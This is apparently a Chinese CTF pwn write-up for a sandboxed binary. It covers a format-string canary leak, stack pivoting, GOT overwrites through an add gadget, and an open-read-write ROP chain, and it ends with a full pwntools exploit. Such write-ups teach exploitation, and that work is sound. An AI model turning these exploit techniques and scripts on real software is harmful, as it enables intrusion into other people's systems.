
> 题目描述：
	Falling star  
	魔法のない私には  
	Falling star  
	黄昏の世界は  
	Falling dream  
	遠くから聞こえた歌は終わりなく  
	混乱，迷茫，漆黑的宇宙中，哪里又才是你的目标呢？到处都是混乱与黑暗，而你，就像被关在这宇宙中的孤星，周围还有连光都逃不出的黑洞，要怎么才能逃离呢？似乎黑暗还没有完全到达，有微小摇曳的光，但渺小的光却如泡沫一般。并且，引力不会放手。似乎你只能接受这一切，静静的，像雪一样，缓缓的沉入海底.....  
	但也许你忽略了什么？曾经在绿色都市风祭市有一位少女便穷尽一切可能却也逃不出命运，但他忽略了一个关键点，也许你也是？  
	Aurora  
	魔法のような光は  
	私を導ていく.......


# 目录

- [程序基本信息](#%E7%A8%8B%E5%BA%8F%E5%9F%BA%E6%9C%AC%E4%BF%A1%E6%81%AF)
- [IDA逆向](#IDA%E9%80%86%E5%90%91)
	- [sub_40375A函数](#sub_40375A%E5%87%BD%E6%95%B0)
	- [sub_403D6B函数](#sub_403D6B%E5%87%BD%E6%95%B0)
	- [sub_401EA4函数](#sub_401EA4%E5%87%BD%E6%95%B0)
	- [sub_40394A+sub_4039F9函数](#sub_40394A+sub_4039F9%E5%87%BD%E6%95%B0)
	- [逻辑](#%E9%80%BB%E8%BE%91)
		- [unk_4038E6函数](#unk_4038E6%E5%87%BD%E6%95%B0)
		- [sub_4039BD+sub_403C97+sub_403CD3函数](#sub_4039BD+sub_403C97+sub_403CD3%E5%87%BD%E6%95%B0)
- [编写攻击脚本（尝试）](#%E7%BC%96%E5%86%99%E6%94%BB%E5%87%BB%E8%84%9A%E6%9C%AC%EF%BC%88%E5%B0%9D%E8%AF%95%EF%BC%89)
	- [先泄露canary：](#%E5%85%88%E6%B3%84%E9%9C%B2canary%EF%BC%9A)
	- [栈溢出：](#%E6%A0%88%E6%BA%A2%E5%87%BA%EF%BC%9A)
- [改变思路](#%E6%94%B9%E5%8F%98%E6%80%9D%E8%B7%AF)
	- [寻找思路](#%E5%AF%BB%E6%89%BE%E6%80%9D%E8%B7%AF)
		- [栈迁移](#%E6%A0%88%E8%BF%81%E7%A7%BB)
		- [后续攻击链思考](#%E5%90%8E%E7%BB%AD%E6%94%BB%E5%87%BB%E9%93%BE%E6%80%9D%E8%80%83)
		- [利用libc构造ORW](#%E5%88%A9%E7%94%A8libc%E6%9E%84%E9%80%A0ORW)
- [篡改 got 地址](#%E7%AF%A1%E6%94%B9%20got%20%E5%9C%B0%E5%9D%80)
	- [寻找 libc 中的可用 gadgets](#%E5%AF%BB%E6%89%BE%20libc%20%E4%B8%AD%E7%9A%84%E5%8F%AF%E7%94%A8%20gadgets)
	- [构建 ROP 链 完成对got地址的篡改](#%E6%9E%84%E5%BB%BA%20ROP%20%E9%93%BE%20%E5%AE%8C%E6%88%90%E5%AF%B9got%E5%9C%B0%E5%9D%80%E7%9A%84%E7%AF%A1%E6%94%B9)
		- [篡改ROP构造详解](#%E7%AF%A1%E6%94%B9ROP%E6%9E%84%E9%80%A0%E8%AF%A6%E8%A7%A3)
	- [最后篡改下来就是这样的](#%E6%9C%80%E5%90%8E%E7%AF%A1%E6%94%B9%E4%B8%8B%E6%9D%A5%E5%B0%B1%E6%98%AF%E8%BF%99%E6%A0%B7%E7%9A%84)
		- [需要注意的是，一开始我们用ROPgadgets找syscall的时候，出现了些问题](#%E9%9C%80%E8%A6%81%E6%B3%A8%E6%84%8F%E7%9A%84%E6%98%AF%EF%BC%8C%E4%B8%80%E5%BC%80%E5%A7%8B%E6%88%91%E4%BB%AC%E7%94%A8ROPgadgets%E6%89%BEsyscall%E7%9A%84%E6%97%B6%E5%80%99%EF%BC%8C%E5%87%BA%E7%8E%B0%E4%BA%86%E4%BA%9B%E9%97%AE%E9%A2%98)
		- [还需要注意的是，经过实际运行和调试下来，只有malloc，write，setvbuf，fprintf符合我们的要求，其他函数都是会进行动态链接的](#%E8%BF%98%E9%9C%80%E8%A6%81%E6%B3%A8%E6%84%8F%E7%9A%84%E6%98%AF%EF%BC%8C%E7%BB%8F%E8%BF%87%E5%AE%9E%E9%99%85%E8%BF%90%E8%A1%8C%E5%92%8C%E8%B0%83%E8%AF%95%E4%B8%8B%E6%9D%A5%EF%BC%8C%E5%8F%AA%E6%9C%89malloc%EF%BC%8Cwrite%EF%BC%8Csetvbuf%EF%BC%8Cfprintf%E7%AC%A6%E5%90%88%E6%88%91%E4%BB%AC%E7%9A%84%E8%A6%81%E6%B1%82%EF%BC%8C%E5%85%B6%E4%BB%96%E5%87%BD%E6%95%B0%E9%83%BD%E6%98%AF%E4%BC%9A%E8%BF%9B%E8%A1%8C%E5%8A%A8%E6%80%81%E9%93%BE%E6%8E%A5%E7%9A%84)
- [系统调用完成ORW](#%E7%B3%BB%E7%BB%9F%E8%B0%83%E7%94%A8%E5%AE%8C%E6%88%90ORW)
	- [最终执行ORW：](#%E6%9C%80%E7%BB%88%E6%89%A7%E8%A1%8CORW%EF%BC%9A)
- [exp](#exp)


# 程序基本信息

![Pasted image 20261130141236.png](<../content/binary/question ctf 2026/img/Pasted image 20261130141236.png>)

- 64位，动态链接，Partial RELRO，开了canary和NX，符号没被剥离

# IDA逆向

![Pasted image 20261130141809.png](<../content/binary/question ctf 2026/img/Pasted image 20261130141809.png>)

符号还是被剥离了，我们来分析一下程序大概的逻辑

## sub_40375A函数

```c
unsigned __int64 sub_40375A()
{
  __int64 v0; // rax
  char buf; // [rsp+7h] [rbp-19h] BYREF
  unsigned __int64 v3; // [rsp+8h] [rbp-18h]
  ssize_t v4; // [rsp+10h] [rbp-10h]
  unsigned __int64 v5; // [rsp+18h] [rbp-8h]

  v5 = __readfsqword(0x28u);
  v3 = 0LL;
  while ( v3 <= 0x2F )
  {
    v4 = read(0, &buf, 1uLL);
    if ( v4 <= 0 || buf == 10 || buf == 13 )
      break;
    v0 = v3++;
    byte_4060E0[v0] = buf;
  }
  return v3;
}
```

- 这个函数用了一个read函数进行逐字节读，我们修改其函数名为read_one_by_one，然后它会往 byte_4060E0 这个 bss上的地址，写入 最多 0x2f 字节的数据
## sub_403D6B函数

```c
unsigned __int64 sub_403D6B()
{
  char buf[24]; // [rsp+0h] [rbp-20h] BYREF
  unsigned __int64 v2; // [rsp+18h] [rbp-8h]

  v2 = __readfsqword(0x28u);
  write(1, "input your star...", 0x12uLL);
  read(0, buf, 4uLL);
  fprintf(stdout, buf);
  write(1, "What are you going to do???", 0x1BuLL);
  return v2 - __readfsqword(0x28u);
}
```

- 这个函数接收 4 字节 的数据，并且后面会用 fprintf 打印出来，修改函数名为 `input_star` 经验证，这里的 fprintf 存在 fmt漏洞，而且刚刚好四个字节，我们能泄露出canary

## sub_401EA4函数

```c
unsigned __int64 __fastcall sub_401EA4(__int64 *a1, __int64 a2)
v8 = a1;
  v7 = a2;
  v25 = __readfsqword(0x28u);
  v2 = a1[1];
  v21[0] = *a1;
  v21[1] = v2;
  v19 = v21[0];
  v20 = v2;
  v22 = 0xDEADBEEF9E3779B9LL;
  v23 = 0x13371337C001D00DLL;
  sub_4014F6(&v22, v21);
  sub_4014F6(&v19, v21);
  sub_4014F6(&v20, v21);
  v19 ^= v22;
  v20 ^= v23;
  v14 = HIDWORD(v19) | ((unsigned __int64)(unsigned int)v19 << 32);
  v14 ^= HIDWORD(v20) ^ ((unsigned __int64)(unsigned int)v20 << 16);
  v14 %= 0xFFFFFFFFFFFFFFC4LL;
  ++v14;
  v15 = 5LL;
  v16 = 0xB118323F04C87B00LL;
  LODWORD(v17) = 0;
  sub_401D2F(v18, v14, 0xB118323F04C87B00LL, (__int64)&v6, v3, v4, 5LL, 0xB118323F04C87B00LL, v17);
  for ( i = 0; i <= 7; ++i )
    v24[i] = (v18[0] >> (8 * (unsigned __int8)i)) ^ 0x38;
  v10 = -1640531527;
  v11 = 608135816;
  for ( j = 0; j <= 15; ++j )
  {
    v10 = 31 * v10 + *((unsigned __int8 *)v8 + j);
    v11 = 131 * v11 + *((unsigned __int8 *)v8 + 15 - j);
  }
  for ( k = 0; k <= 7; ++k )
  {
    v10 ^= v10 << 13;
    v10 ^= v10 >> 17;
    v10 ^= 32 * v10;
    v11 ^= v11 << 13;
    v11 ^= v11 >> 17;
    v11 ^= 32 * v11;
    *(_BYTE *)(4 * k + v7) = v10 ^ v24[k];
    *(_BYTE *)(4 * k + 1LL + v7) = BYTE1(v10) ^ v24[((_BYTE)k + 1) & 7];
    *(_BYTE *)(4 * k + 2LL + v7) = v11 ^ v24[((_BYTE)k + 2) & 7];
    *(_BYTE *)(4 * k + 3LL + v7) = BYTE1(v11) ^ v24[((_BYTE)k + 3) & 7];
```

- 这个函数相当复杂，我们先暂时命名这个函数为 I_donot_know，不过看下来感觉像一串加密函数

接下来的几个函数都相当复杂，我们暂时略过，之后去找有具体功能的函数

## sub_40394A+sub_4039F9函数

```c
unsigned __int64 sub_40394A()
{
  unsigned __int64 v1; // [rsp+8h] [rbp-8h]

  v1 = __readfsqword(0x28u);
  setvbuf(stdin, 0LL, 2, 0LL);
  setvbuf(stdout, 0LL, 2, 0LL);
  sub_4039F9();
  return v1 - __readfsqword(0x28u);
}

__int64 sub_4039F9()
{
  int v1; // [rsp+Ch] [rbp-34h]
  unsigned __int64 i; // [rsp+10h] [rbp-30h]
  __int64 v3; // [rsp+18h] [rbp-28h]

  v3 = seccomp_init(2147418112LL);
  if ( v3 )
  {
    v1 = seccomp_rule_add(v3, 0x80000000LL, 1LL, 1LL);
    if ( v1 < 0 )
      goto LABEL_10;
    for ( i = 0LL; i <= 3; ++i )
    {
      v1 = seccomp_rule_add(v3, 0x80000000LL, (unsigned int)dword_404100[i], 0LL);
      if ( v1 < 0 )
        goto LABEL_10;
    }
    v1 = seccomp_load(v3);
    if ( v1 < 0 )
    {
LABEL_10:
      *__errno_location() = -v1;
      seccomp_release(v3);
      return 0xFFFFFFFFLL;
    }
    else
    {
      seccomp_release(v3);
      return 0LL;
    }
  }
  else
  {
    *__errno_location() = 12;
    return 0xFFFFFFFFLL;
  }
}
```

- 可以发现这是一个进行seccomp沙箱创建的函数，用 `seccomp-tools` 检测一下哪些系统调用被阻止了

![Pasted image 20261130144735.png](<../content/binary/question ctf 2026/img/Pasted image 20261130144735.png>)

- 还行吧，被拦截的并不多，并且write(2,....,....)是可以用的，但是总感觉大概 execve 也是被杀的
## 逻辑

```c
dword_406110 = memcmp(s1, &unk_404020, 0x20uLL) == 0;
if ( dword_406110 )
	sub_4038E6(s1);
else
    sub_4039BD(s1);
```

- 这里可以发现会通过比对 s1 和 unk_404020 是否相等，相等就会进入 sub_4038E6，不相等就会进入 sub_4039BD
- 这里的 s1 是 sub_402BB4(v5, &unk_4060F0, s1); 函数进行各种复杂计算得出来的变量，unk_404020 是一个在 rodata 节下的一个常量

### unk_4038E6函数

```c
unsigned __int64 sub_4038E6()
{
  unsigned __int64 v1; // [rsp+8h] [rbp-8h]

  v1 = __readfsqword(0x28u);
  write(1, "Yes! You're in!\n", 0x10uLL);
  write(1, "You win! Shell ready :)\n", 0x18uLL);
  system("/bin/sh");
  return v1 - __readfsqword(0x28u);
}
```

- 非常明显啊，如果让他们相等，就能直接getshell了，可是难如登天！

### sub_4039BD+sub_403C97+sub_403CD3函数

```c
unsigned __int64 sub_4039BD()
{
  unsigned __int64 v1; // [rsp+8h] [rbp-8h]

  v1 = __readfsqword(0x28u);
  sub_403C97();
  sub_403CD3();
  return v1 - __readfsqword(0x28u);
}

sub_403c97是一个激活沙箱的函数

unsigned __int64 sub_403CD3()
{
  char buf[104]; // [rsp+0h] [rbp-70h] BYREF
  unsigned __int64 v2; // [rsp+68h] [rbp-8h]

  v2 = __readfsqword(0x28u);
  read(0, buf, 0x90uLL);
  return v2 - __readfsqword(0x28u);
}
```

- 这里可以发现buf存在明显的栈溢出，结合之前的system之类的函数，我们大概可以利用 fmt 先泄露出 canary，然后栈溢出劫持控制流到 system


# 编写攻击脚本（尝试）

## 先泄露canary：

```python
gdb.attach(p, b'b *0x403DBB')
p.sendline(b'Skip')
p.recvuntil(b'star...')
p.send(b'%8$p')
print(p.recv())
```

![Pasted image 20261130150556.png](<../content/binary/question ctf 2026/img/Pasted image 20261130150556.png>)

经过gdb，调试，能得到canary的偏移为 ： `8`，
可恶啊，明明偏移10就能拿到 libc 的地址了，可惜我们最多只能输入四个字节，`%10$p` 已经是五字节了

## 栈溢出：

```python
from pwn import *

context.terminal = ['tmux', 'new-window']
context.arch = 'amd64'
context.log_level='debug'

p=process(b'./pwn')
# elf = ELF('./chall')
# p=remote('nc1.ctfplus.cn',36311)

gdb.attach(p, 'b *0x0403CDF')
p.sendline(b'Skip')
p.recvuntil(b'star...')
p.send(b'%8$p')

p.recvuntil(b'What are you going to do???')
canary_bytes = p.recv(0x12)
canary = int(canary_bytes, 16)
log.success(f"Canary: {hex(canary)}")

payload=cyclic(0x70-0x8)+p64(canary)+p64(0)
payload+=p64(0x403929)+p64(0)*2
p.sendline(payload)

p.interactive()
```

![Pasted image 20261130153429.png](<../content/binary/question ctf 2026/img/Pasted image 20261130153429.png>)

- 果然，被沙箱给杀死了

---

# 改变思路

沙箱给write放行了 fd=2，这很不寻常，结合前面的机制，一般就只能用ORW了

## 寻找思路

先看看有没有可用的gadgets

![Pasted image 20261130160404.png](<../content/binary/question ctf 2026/img/Pasted image 20261130160404.png>)

![Pasted image 20261130160525.png](<../content/binary/question ctf 2026/img/Pasted image 20261130160525.png>)

```
0x0000000000403e94 : mov ebx, dword ptr [rbp - 8] ; leave ; ret
0x0000000000403eaa : mov edx, esi ; mov rbx, qword ptr [rbp - 8] ; leave ; ret
0x000000000040133d : pop rbp ; ret
```

既然要执行ORW，我们肯定是要控制栈空间为可知的，由于我们程序初始所在栈空间是被RELRO随机化的，所以先迁移到bss上进行read

### 栈迁移

![Pasted image 20261130161955.png](<../content/binary/question ctf 2026/img/Pasted image 20261130161955.png>)

使用 `0x406200` 作为我们的栈地址，因为需要足够的空间给程序进行开拓，如果太靠近bss的下界的话，很容易跑到只有r--p的段上，导致程序崩溃，然后调用read

![Pasted image 20261130162332.png](<../content/binary/question ctf 2026/img/Pasted image 20261130162332.png>)

```python
target_bss=0x406200
read_f=0x403CEE
stack_migrate = cyclic(0x68)+p64(canary)+p64(target_bss+0x70)+p64(read_f)
p.sendline(stack_migrate)
# better
p.send(stack_migrate.ljust(0x90,b'\x00'))
```

![Pasted image 20261130162713.png](<../content/binary/question ctf 2026/img/Pasted image 20261130162713.png>)

- 栈迁移成功

> [!ERROR]
> 注意这里得用sendline不能用send，因为send会导致我们read还有0x10的残余，导致第二次read输入会先填充上一次read的缓冲，导致第二次read会少读0x10字节！，不过最好的就是send(0x90)是最好的

### 后续攻击链思考

> 这里我们既然要执行ORW，但是程序里虽然有write，read之类的外部函数，但我们还缺少一个open，也就是说，我们要先泄露出 libc 地址，计算出libc基址后，去题目提供的 libc.so.6 中提取出 open 函数以及其他gadgets

### 利用libc构造ORW

- 要想输出flag的话，我们可以用write函数，不能用fprintf的原因是我们这里已经被沙箱禁止了 write(1,...,...)了，只能利用标准错误来输出信息，也就是 write(2,....,.....)
- 这里用系统调用最好

可是程序里没有 pop rsi 和 pop rdx 以及 rax ，怎么办呢

```
0x0000000000401e9e : mov rax, qword ptr [rbp - 0x38] ; leave ; ret
0x000000000040133c : add dword ptr [rbp - 0x3d], ebx ; nop ; ret
0x0000000000403e93 : mov rbx, qword ptr [rbp - 8] ; leave ; ret
0x000000000040139d : leave ; ret
0x000000000040133d : pop rbp ; ret
```

我们发现这里有一个 add 指令，我们可以利用这个来进行对 `rbp - 0x3d` 的位置写入，比如把某个函数的got篡改成其他的函数，至于ebx，可以通过mov rbx这一条来控制，所以我们就有了任意地址写的能力

> 既然我们没有 pop rdi，pop rsi 之类的 gadgets，但是结合题目提供的libc和程序内已经存在的库函数，可以通过篡改got地址来实现调用我们的gadgets的调用

# 篡改 got 地址

## 寻找 libc 中的可用 gadgets

通过 `ROPgadgets` 的寻找，我们找到了如下gadgets，这样我们就能通过修改GOT地址，最后完成 ORW

```
0x0000000000029db4 : syscall
0x126ad9: syscall; ret
0x0000000000045eb0 : pop rax ; ret
0x000000000002a3e5 : pop rdi ; ret
0x000000000002be51 : pop rsi ; ret
0x000000000011f437 : pop rdx ; pop r12 ; ret
0x0000000000090468 : pop rax ; pop rdx ; pop rbx ; ret
0x000000000040101a : ret
```

## 构建 ROP 链 完成对got地址的篡改

```python
# 篡改 fprintf 的got地址  这个是 pop rdi
pop_rdi = e.sym['fprintf']
target_bss2=target_bss + 0x100   # 0x406300
pay = flat(
    target_bss + 0x10 + 0x8, mov_rbx, 
    ((0x000000000002a3e5 - libc.sym['fprintf']) & mask_64), 
    e.got['fprintf'] + 0x3d, 
    add_change_value
    )
pay+=flat(pop_rbp, target_bss2+0x70, read_f)
pay = pay.ljust(0x68, b'\x00') + flat(canary, target_bss, leave_ret)
p.send(pay.ljust(0x90,b'\x00'))
```

这是我们单条对某个函数的篡改ROP链，这里解释一下，

首先，由于我们第一次栈迁移后会调用程序内部的read，我们能输入0x70发生栈溢出，而我们输入的地址是 target_bss，所以可以把篡改 GOT 的操作放在栈的开头，这样栈溢出我们我们利用 `leave_ret` 就能栈迁移到 我们篡改逻辑所在的地址，进而去执行。

由于要修改 fprintf 为对应的pop rdi 的地址，众所周知，在libc中，存储的是偏移，所以我们通过计算fprintf与pop rdi这个gadgets的偏移量，然后再进行相加

```
0x000000000040133c : add dword ptr [rbp - 0x3d], ebx ; nop ; ret
0x0000000000403e93 : mov rbx, qword ptr [rbp - 8] ; leave ; ret
```

由于最终相加的ebx偏移是要取rbp-8的位置的，所以要精心构造这一串ROP，

### 篡改ROP构造详解

1. `flat(canary, target_bss, leave_ret)` 中 有 pop rbp，所以对target_bss一开始存放 一个 rbp，这样就能修改rbp为某个值，由于 `mov rbx, qword ptr [rbp - 8]`，rbp - 8 得是 libc偏移，因为 `target_bss` 一开始 是 `target_bss + 0x10 + 0x8, mov_rbx`，我们的偏移值 `((0x000000000002a3e5 - libc.sym['fprintf']) & mask_64)` 落在 target_bss + 0x10 的位置，所以一开始的rbp得设置 为 `target_bss + 0x10`，又由于 `mov rbx, [rbp-8]`，所以是 `bss_target + 0x10 + 0x8`
2. 我们是如何设置这个偏移值的呢，先用目标替换gadgets在libc中的偏移减去要篡改的函数在libc中的偏移，就能算出它们之间的距离，然后用 `add dword ptr [rbp - 0x3d], ebx` 对 要篡改的函数的GOT地址加上这个位移，即可得到对应的gadgets。

> 这里需要注意的是，因为我们是通过修改GOT的，所以这个函数必须得在程序里被调用过一次，否则GOT表存储的就还是其对应在libc中的偏移，调用过完成动态链接后其GOT会被修改为 `0x7fxxxxxxxxxxxxxx`之类的地址，这样就是程序运行时可以调用的真实地址了

3. 由于 `mov rbx` 后还有一个 leave; ret，所以我们得顺势而为，把 rbp 修改为要篡改的函数的GOT地址，由于是 `add dword ptr [rbp - 0x3d]`，所以`e.got['fprintf']` 还得加上  `0x3d`
4. 最后调用add完成位移的相加
5. add最后还有个ret，我们顺势而为用这个ret再导航到 下一次输入，接着继续发送这样的ROP，从而继续修改，这样就能把我们的整个篡改ROP流程给接上了
6. 由于rbp是被污染为GOT的，我们还得先调用 pop rbp 修改 rbp为合法地址，然后接着调用 read

- 这里得讲解一下 `((0x000000000002a3e5 - libc.sym['fprintf']) & mask_64)` 是什么意思

---

假设，我们是 `(0x50-0x100)&(2**64-1)`，这里的mask_64就是 2\*\*64-1，对应 `0xffffffffffffffff`

由于add操作只能对正数进行相加，所以得利用二进制下的补码运算来进行负数的运算

0x50-0x100说明偏移是负数，减下来就是 -176，它的64位补码就是 2^64 - 176，也就是 `0xffffffffffffff50`，用add对 0xffffffffffffff50 和 0x7f52124585a41801 进行相加的话，
在64位无符号下会发生截断，最后就是 (0xffffffffffffff50 + 0x7f52124585a41801) mod 2^64

也就是 0x7f52124585a41751，这样我们就完成了减法，如果相加是正的话，就不存在这些了，add直接相加就好

---

## 最后篡改下来就是这样的

```
fprintf -> pop rdi
malloc -> pop rsi
setvbuf -> pop rax, pop rdx, pop rbx
write -> syscall
```

### 需要注意的是，一开始我们用ROPgadgets找syscall的时候，出现了些问题

由于 ROPgadgets 找到 syscall 后 就不会往下接着找了，导致我们不知道syscall后面是什么，最后调试下来发现后面是jmp，直接破坏了我们的ROP链，

![Pasted image 20261201201419.png](<../content/binary/question ctf 2026/img/Pasted image 20261201201419.png>)

所以得用objdump进行查找：

![Pasted image 20261201202023.png](<../content/binary/question ctf 2026/img/Pasted image 20261201202023.png>)

![Pasted image 20261201202035.png](<../content/binary/question ctf 2026/img/Pasted image 20261201202035.png>)

找到任意相邻的 `syscall; ret;` 后就对地址范围进行命令验证：

![Pasted image 20261201202055.png](<../content/binary/question ctf 2026/img/Pasted image 20261201202055.png>)

发现确实是符合我们的要求，所以就用这个syscall

### 还需要注意的是，经过实际运行和调试下来，只有malloc，write，setvbuf，fprintf符合我们的要求，其他函数都是会进行动态链接的

- 由于只有四个函数满足我们的要求，但是我们却有五个gadgets：

```
pop rdi
pop rsi
pop rdx
pop rax
syscall
```

- 所以就得想办法找到一个能一次性设置两个寄存器的gadgets，使用ROPgadgets >> file 保存为文件后，用 grep 进行查找：

![Pasted image 20261201201213.png](<../content/binary/question ctf 2026/img/Pasted image 20261201201213.png>)

- 这里就看有两个或以上高亮存在的命令就行了，这样我们就找到了能一次性设置两个参数并且结尾还是 ret 的 gadgets

![Pasted image 20261201201228.png](<../content/binary/question ctf 2026/img/Pasted image 20261201201228.png>)

# 系统调用完成ORW

最终我们执行完了所有的篡改

但是系统自带的read块最多只能输入0x70字节，而我们的ORW链需要很大的空间，为了减少多次反复跳转，最好一次性发完执行，所以先系统调用read，让我们能输入很多内容：

```python
pay=flat(pop_rax_rdx_rbx,0,0x1000,0,pop_rdi, 0, pop_rsi, target_bss5-0x30, syscall)
pay=pay.ljust(0x68, b'\x00')+flat(canary, target_bss5-0x8, leave_ret)
p.send(pay.ljust(0x90,b'\x00'))
```

- 这里首先通过栈溢出，再执行系统调用 read

## 最终执行ORW：

```python
ret=0x000000000040101a
pay=b'./flag\x00\x00'+p64(ret)*0x10

pay+=flat(pop_rax_rdx_rbx,2,0,0,pop_rdi, target_bss5-0x30, pop_rsi,0,syscall)
pay+=flat(pop_rax_rdx_rbx,0,0x50,0,pop_rdi,3,pop_rsi,target_bss5+0x200,syscall)
pay+=flat(pop_rax_rdx_rbx,1,0x50,0,pop_rdi,2,pop_rsi,target_bss5+0x200,syscall)

p.send(pay)
```

- 需要注意的是一开始系统调用read给我们开辟输入空间的最后，syscall 会 ret，为了确保输入完后控制流能进入我们的 ORW ROP 链，所以得精心设置 rbp，进而影响 rsp
- 我们在target_bss5 - 0x30 上进行输入，是因为 前面的 leave_ret，会把rsp迁移到 target_bss5上，后来执行我们的read系统调用有一堆gadgets，最后rsp会落在target_bss5 - 某个值的区域上，我们正好把ORW ROP 写在这个上面，就能进而调用我们的ORW
- 由于这个值不好估算，也很麻烦，我们直接在ORW上用很多个 ret ，这样我们进行一个大概值的估计，最终只要能落在 这 10 个 ret的任一位置，都能成功执行 ORW

![Pasted image 20261201204329.png](<../content/binary/question ctf 2026/img/Pasted image 20261201204329.png>)

![Pasted image 20261201204531.png](<../content/binary/question ctf 2026/img/Pasted image 20261201204531.png>)

- 可以看到，完美执行

---
# exp

```python
from pwn import *

context.terminal = ['tmux', 'new-window']
context.arch = 'amd64'
context.log_level='debug'

# p=process(b'./pwn')
e=ELF('./pwn')
libc=ELF('./libc.so.6')
p=remote('nc1.ctfplus.cn',47654)

# 填充一开始的输入
p.sendline(b'Skip')

# 泄露canary
p.recvuntil(b'star...')
p.send(b'%8$p')
p.recvuntil(b'What are you going to do???')
canary_bytes = p.recv(0x12)
canary = int(canary_bytes, 16)
log.success(f"Canary: {hex(canary)}")

# 栈迁移
target_bss=0x406200
read_f=0x403CEE
leave_ret=0x000000000040139d
add_change_value=0x000000000040133c
pop_rbp=0x000000000040133d
mask_64=2**64-1
mov_rbx=0x0000000000403e93

stack_migrate = cyclic(0x68)+p64(canary)+p64(target_bss+0x70)+p64(read_f)
p.send(stack_migrate.ljust(0x90,b'\x00'))

# 篡改 fprintf 的got地址  这个是 pop rdi
pop_rdi = e.sym['fprintf']
target_bss2=target_bss + 0x100   # 0x406300
pay = flat(
    target_bss + 0x10 + 0x8, mov_rbx, 
    ((0x000000000002a3e5 - libc.sym['fprintf']) & mask_64), 
    e.got['fprintf'] + 0x3d, 
    add_change_value
    )
pay+=flat(pop_rbp, target_bss2+0x70, read_f)
pay = pay.ljust(0x68, b'\x00') + flat(canary, target_bss, leave_ret)
p.send(pay.ljust(0x90,b'\x00'))

# 篡改 malloc 的got地址  这个是 pop rsi
pop_rsi = e.sym['malloc']
target_bss3=target_bss2 + 0x100   # 0x406400
pay = flat(
    target_bss2 + 0x10 + 0x8, mov_rbx, 
    ((0x000000000002be51 - libc.sym['malloc']) & mask_64), 
    e.got['malloc'] + 0x3d, 
    add_change_value
    )
pay+=flat(pop_rbp, target_bss3+0x70, read_f)
pay = pay.ljust(0x68, b'\x00') + flat(canary, target_bss2, leave_ret)
p.send(pay.ljust(0x90,b'\x00'))

# 篡改 setvbuf 的got地址  这个是 pop rax, pop rdx, pop rbx
pop_rax_rdx_rbx = e.sym['setvbuf']
target_bss4=target_bss3 + 0x100   # 0x406500
pay = flat(
    target_bss3 + 0x10 + 0x8, mov_rbx, 
    ((0x0000000000090468 - libc.sym['setvbuf']) & mask_64), 
    e.got['setvbuf'] + 0x3d, 
    add_change_value
    )
pay+=flat(pop_rbp, target_bss4+0x70, read_f)
pay = pay.ljust(0x68, b'\x00') + flat(canary, target_bss3, leave_ret)
p.send(pay.ljust(0x90,b'\x00'))

# gdb.attach(p)
# 篡改 write 的got地址  这个是 syscall
syscall = e.sym['write']
target_bss5=target_bss4 + 0x100  # 0x406600
pay = flat(
    target_bss4 + 0x10 + 0x8, mov_rbx, 
    ((0x126ad9 - libc.sym['write']) & mask_64), 
    e.got['write'] + 0x3d, 
    add_change_value
    )
pay+=flat(pop_rbp, target_bss5+0x70, read_f)
pay = pay.ljust(0x68, b'\x00') + flat(canary, target_bss4, leave_ret)
p.send(pay.ljust(0x90,b'\x00'))

pay=flat(pop_rax_rdx_rbx,0,0x1000,0,pop_rdi, 0, pop_rsi, target_bss5-0x30, syscall)
pay=pay.ljust(0x68, b'\x00')+flat(canary, target_bss5-0x8, leave_ret)
p.send(pay.ljust(0x90,b'\x00'))

ret=0x000000000040101a
pay=b'./flag\x00\x00'+p64(ret)*0x10

# O R W
pay+=flat(pop_rax_rdx_rbx,2,0,0,pop_rdi, target_bss5-0x30, pop_rsi,0,syscall)
pay+=flat(pop_rax_rdx_rbx,0,0x50,0,pop_rdi,3,pop_rsi,target_bss5+0x200,syscall)
pay+=flat(pop_rax_rdx_rbx,1,0x50,0,pop_rdi,2,pop_rsi,target_bss5+0x200,syscall)

p.send(pay)

p.interactive()
```

![Pasted image 20261201204652.png](<../content/binary/question ctf 2026/img/Pasted image 20261201204652.png>)